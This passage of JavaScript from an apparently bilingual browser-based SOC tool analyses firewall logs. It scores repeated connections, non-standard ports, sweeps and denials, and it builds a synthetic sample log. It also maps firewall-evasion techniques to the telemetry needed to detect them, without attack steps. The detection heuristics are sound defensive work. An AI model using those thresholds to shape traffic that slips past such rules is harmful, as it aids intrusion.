    var rk = Object.keys(repetidos).sort(function (a, b) { return repetidos[b] - repetidos[a]; })[0];
    if (rk && repetidos[rk] >= 30) out.push({ p: 20, es: rk + ' recibió ' + repetidos[rk] + ' conexiones permitidas: patrón repetitivo (puede ser legítimo o control remoto). Brechas: EV06, EV12.', en: rk + ' received ' + repetidos[rk] + ' allowed connections: a repetitive pattern (may be legitimate or remote control). Gaps: EV06, EV12.' });
    if (noEst) out.push({ p: 15, es: noEst + ' conexión(es) permitida(s) a puertos no estándar en destinos externos. Brechas: EV03, EV04.', en: noEst + ' allowed connection(s) to non-standard ports on external destinations. Gaps: EV03, EV04.' });
    Object.keys(porSrc).forEach(function (s) {
      var x = porSrc[s], d = Object.keys(x.dsts).length, p = Object.keys(x.ports).length;
      if (d >= 20 || p >= 15) out.push({ p: 15, es: 'Barrido desde ' + s + ': ' + d + ' destinos y ' + p + ' puertos distintos.', en: 'Sweep from ' + s + ': ' + d + ' distinct destinations and ' + p + ' distinct ports.' });
      if (x.den >= 100) out.push({ p: 10, es: s + ' fue denegado ' + x.den + ' veces.', en: s + ' was denied ' + x.den + ' times.' });
    });
    out.sort(function (a, b) { return b.p - a.p; });
    var score = Math.min(100, out.reduce(function (t, x) { return t + x.p; }, 0));
    return { score: score, out: out, st: st };
  }
  var FW_EJEMPLO = (function () {
    var l = [];
    for (var i = 0; i < 3; i++) l.push('date=2026-12-08 time=02:00:0' + i + ' action=allow srcip=10.0.0.15 dstip=8.8.8.8 dstport=53 proto=17 msg="dns query"');
    l.push('action=allow srcip=10.0.0.20 dstip=203.0.113.50 dstport=443 proto=6 sentbyte=62914560');
    for (var j = 0; j < 30; j++) l.push('action=allow srcip=10.0.0.30 dstip=198.51.100.9 dstport=443 proto=6');
    for (var p = 1; p <= 25; p++) l.push('action=deny srcip=198.51.100.77 dstip=10.0.1.' + p + ' dstport=' + (1000 + p) + ' proto=6');
    l.push('action=allow srcip=10.0.0.40 dstip=192.0.2.44 dstport=8081 proto=6');
    l.push('type=event subtype=system msg="firewall policy modified by admin"');
    return l.join('\n');
  })();
  function fwResultadoHtml(texto, titulo) {
    var lista = parseListaLegit(fwLeerLegit());
    if (String(texto).length > FW_MAX_TEXTO) return '<div class="warn">' + esc(L('El texto supera 20 MB. Analiza una parte del archivo.', 'The text is larger than 20 MB. Analyze part of the file.')) + '</div>';
    var recs = parseFw(String(texto));
    if (!recs.length) return '<div class="warn">' + esc(L('No se reconocieron registros de firewall. Formatos: pares clave=valor (syslog, FortiGate, iptables) o CSV con cabecera.', 'No firewall records were recognized. Formats: key=value pairs (syslog, FortiGate, iptables) or CSV with a header.')) + '</div>';
    var res = analizarFw(recs, lista), st = res.st;
    var extra = '<div class="muted small">' + esc(L('Registros: ', 'Records: ')) + st.total + ' · ' + esc(L('denegados: ', 'denied: ')) + st.den + ' · ' + esc(L('permitidos: ', 'allowed: ')) + st.perm + (lista.length ? ' · ' + esc(L('excluidos por lista legítima: ', 'excluded as legitimate: ')) + st.excl : '') + '</div>';
    if (!res.out.length) res.out.push({ p: 0, es: 'No se detectaron patrones con las reglas actuales. Eso no prueba que no haya actividad: revisa también la telemetría que falta en la pestaña.', en: 'No patterns were detected with the current rules. That does not prove there is no activity: also review the telemetry that is missing in this tab.' });
    var consejoFw = {
      alto: L('Revisa primero las detecciones de mayor puntaje y valida cada una con el dueño del activo antes de bloquear. Conserva los logs sin modificar.', 'Review the highest-scoring detections first and validate each one with the asset owner before blocking. Keep the logs unmodified.'),
      medio: L('Valida las detecciones con el dueño del activo. Algunas pueden ser tráfico legítimo; documenta las que lo sean.', 'Validate the detections with the asset owner. Some may be legitimate traffic; document those that are.'),
      bajo: L('Sin señales fuertes con estas reglas. Revisa la telemetría que falta en la pestaña para ver qué no se está registrando.', 'No strong signals with these rules. Review the telemetry that is missing in this tab to see what is not being logged.')
    }[nivelDe(res.score)];
    return bloqueResultado(titulo, res, extra, consejoFw);
  }
  var fwUltimo = '';
  function fwCardHtml() {
    return '<div class="card" id="fwCard"><h3>' + esc(L('Analizar logs de firewall', 'Analyze firewall logs')) + '</h3>' +
      '<p class="muted small">' + esc(L('Sube un archivo o pega registros. Formatos: pares clave=valor (syslog, FortiGate, iptables) o CSV con cabecera. Todo se analiza en tu navegador.', 'Upload a file or paste records. Formats: key=value pairs (syslog, FortiGate, iptables) or CSV with a header. Everything is analyzed in your browser.')) + '</p>' +
      '<label class="field"><span>' + esc(L('Archivo de logs', 'Log file')) + '</span><input type="file" id="fwFile" accept=".log,.txt,.csv,text/plain,text/csv"></label>' +
      '<label class="field"><span>' + esc(L('O pega los registros', 'Or paste the records')) + '</span><textarea id="fwTexto" rows="5" data-style="width:100%"></textarea></label>' +
      '<label class="field"><span>' + esc(L('IPs o rangos legítimos (opcional)', 'Legitimate IPs or ranges (optional)')) + '</span><textarea id="fwLegit" rows="2" data-style="width:100%" placeholder="8.8.8.8, 203.0.113.0/24">' + esc(fwLeerLegit()) + '</textarea></label>' +
      '<p class="muted small">' + esc(L('Estas direcciones no generan alertas de DNS, salida de datos, conexiones repetidas ni barridos. Se guardan solo en este navegador.', 'These addresses do not raise DNS, outbound data, repeated connection or sweep alerts. Saved only in this browser.')) + '</p>' +
      '<div class="row start"><button class="btn sm" id="fwGo" type="button">' + esc(L('Analizar', 'Analyze')) + '</button><button class="ghost sm" id="fwEj" type="button">' + esc(L('Usar ejemplo', 'Use example')) + '</button></div>' +
      '<div id="fwOut" role="status" aria-live="polite">' + fwUltimo + '</div></div>';
  }
  function bindFw(el) {
    var go = el.querySelector('#fwGo'), ej = el.querySelector('#fwEj'), fil = el.querySelector('#fwFile'), ta = el.querySelector('#fwTexto'), leg = el.querySelector('#fwLegit');
    if (leg) leg.onchange = function () { fwGuardarLegit(leg.value); };
    if (!go) return;
    var mostrar = function (html) { fwUltimo = html; el.querySelector('#fwOut').innerHTML = html; };
    go.onclick = function () {
      var t = ta.value.trim();
      if (!t) { mostrar('<div class="warn">' + esc(L('Pega registros o elige un archivo.', 'Paste records or choose a file.')) + '</div>'); return; }
      mostrar(fwResultadoHtml(t, L('Análisis de logs de firewall', 'Firewall log analysis')));
    };
    ej.onclick = function () { ta.value = FW_EJEMPLO; go.click(); };
    fil.onchange = function (e) {
      var f = e.target.files[0]; if (!f) return;
      if (f.size > FW_MAX_TEXTO) { mostrar('<div class="warn">' + esc(L('El archivo supera 20 MB. Analiza una copia más pequeña.', 'The file is larger than 20 MB. Analyze a smaller copy.')) + '</div>'); return; }
      f.text().then(function (t) { mostrar(fwResultadoHtml(t, f.name)); }).catch(function () { mostrar('<div class="warn">' + esc(L('No se pudo leer el archivo.', 'The file could not be read.')) + '</div>'); });
    };
  }
  function renderFirewall(el) {
    if (!el) return;
    var sel = leerFuentes();
    var fuentes = D.FUENTES.map(function (f) {
      return '<label class="hv-check"><input type="checkbox" data-f="' + f.id + '" ' + (sel[f.id] ? 'checked' : '') + '> <span>' + esc(en() ? f.en : f.es) + '</span></label>';
    }).join('');
    var cub = 0, par = 0, sin = 0;
    var tarjetas = D.BRECHAS.map(function (b) {
      var tel = b.es.telemetria, n = tel.filter(function (x) { return sel[x]; }).length;
      var estado = n === tel.length ? 'ok' : n === 0 ? 'no' : 'par';
      if (estado === 'ok') cub++; else if (estado === 'par') par++; else sin++;
      var t = en() ? b.en : b.es;
      var etiqueta = { ok: L('Cubierta', 'Covered'), par: L('Parcial', 'Partial'), no: L('Sin cobertura', 'No coverage') }[estado];
      var cls = { ok: 'bajo', par: 'medio', no: 'crit' }[estado];
      var fuentesHtml = tel.map(function (x) {
        var f = D.FUENTES.filter(function (q) { return q.id === x; })[0];
        return '<li class="' + (sel[x] ? 'si' : 'no') + '">' + (sel[x] ? '✔ ' : '✖ ') + esc(en() ? f.en : f.es) + '</li>';
      }).join('');
      return '<article class="hv-brecha ' + cls + '" data-est="' + estado + '">' +
        '<header><div><span class="hv-mitre">' + esc(b.mitre) + '</span> <span class="muted small">' + esc(b.tactica) + '</span><h3>' + esc(t.nombre) + '</h3></div><span class="hv-badge ' + cls + '">' + esc(etiqueta) + '</span></header>' +
        '<p>' + esc(t.idea) + '</p>' +
        '<div class="hv-cols"><div><b>' + esc(L('Telemetría necesaria', 'Telemetry required')) + '</b><ul class="hv-tel">' + fuentesHtml + '</ul></div>' +
        '<div><b>' + esc(L('Dónde suele fallar', 'Where it usually fails')) + '</b><p>' + esc(t.puntos) + '</p>' +
        '<b>' + esc(L('Controles que la reducen', 'Controls that reduce it')) + '</b><p>' + esc(t.controles) + '</p></div></div></article>';
    }).join('');
    var total = D.BRECHAS.length;
    el.innerHTML = '<div class="hv-hero hv-hero-rosa"><h2>' + esc(L('Brechas de firewall: qué no estás viendo', 'Firewall gaps: what you are not seeing')) + '</h2>' +
      '<p>' + esc(L('Técnicas que usan atacantes para pasar un firewall local o en la nube, vistas desde la detección. Marca la telemetría que tienes para ver qué cobertura real tienes. No incluye pasos para ejecutarlas.', 'Techniques attackers use to get past a local or cloud firewall, seen from detection. Mark the telemetry you have to see your real coverage. It does not include steps to carry them out.')) + '</p></div>' +
      fwCardHtml() + '<div class="card"><h3>' + esc(L('Mi telemetría', 'My telemetry')) + '</h3><div class="hv-checks">' + fuentes + '</div>' +
        '<p class="muted small">' + esc(L('Se guarda solo en este navegador.', 'Saved only in this browser.')) + '</p></div>' +
      '<div class="hv-kpis"><div class="hv-kpi bajo"><b>' + cub + '</b><span>' + esc(L('cubiertas', 'covered')) + '</span></div>' +
        '<div class="hv-kpi medio"><b>' + par + '</b><span>' + esc(L('parciales', 'partial')) + '</span></div>' +
        '<div class="hv-kpi crit"><b>' + sin + '</b><span>' + esc(L('sin cobertura', 'no coverage')) + '</span></div>' +
        '<div class="hv-kpi"><b>' + total + '</b><span>' + esc(L('técnicas en total', 'techniques in total')) + '</span></div></div>' +
      '<div class="hv-grid">' + tarjetas + '</div>';
    bindFw(el);
    el.querySelectorAll('[data-f]').forEach(function (c) {
      c.addEventListener('change', function () { var o = leerFuentes(); o[c.dataset.f] = c.checked; guardarFuentes(o); renderFirewall(el); });
    });
  }

  /* Botones de la portada: data-go cambia de pestaña, data-click dispara un control existente. */
  document.addEventListener('click', function (e) {
    var t = e.target;
    if (!t || !t.closest) return;
    var ex = t.closest('[data-export]');
    if (ex && window.__hvUltimo) { var u = window.__hvUltimo; descargarJson('soclens-' + u.herramienta + '-' + new Date().toISOString().slice(0, 10) + '.json', u); return; }
    var g = t.closest('[data-go]');
    if (g && typeof window.showTab === 'function') { window.showTab(g.dataset.go); return; }
    var k = t.closest('[data-click]');
    if (k && k.dataset.click === 'file') { var f = document.getElementById('file'); if (f) f.click(); }
  });

  /* ================= API pública ================= */
  window.SOC_HERR_UI = {
    render: function (tab) {
      if (tab === 'analiza') renderAnaliza($('t-analiza'));
      else if (tab === 'sandbox') renderSandbox($('t-sandbox'));
      else if (tab === 'fw') renderFirewall($('t-fw'));
    },
    _analizarUrl: analizarUrl,
    _analizarDominio: analizarDominio,
    _analizarFw: function (t, lista) { return analizarFw(parseFw(t), lista ? parseListaLegit(lista) : []); },
    _parseListaLegit: parseListaLegit,
    _parseFw: parseFw,
    _ejemploFw: FW_EJEMPLO,
    _analizarCorreo: analizarCorreo,
    _ejemploCorreo: EJEMPLO_CORREO,
    _descargarJson: descargarJson,
    _analizarArchivo: analizarArchivo,
    _analizarComandos: analizarComandos
  };
})();
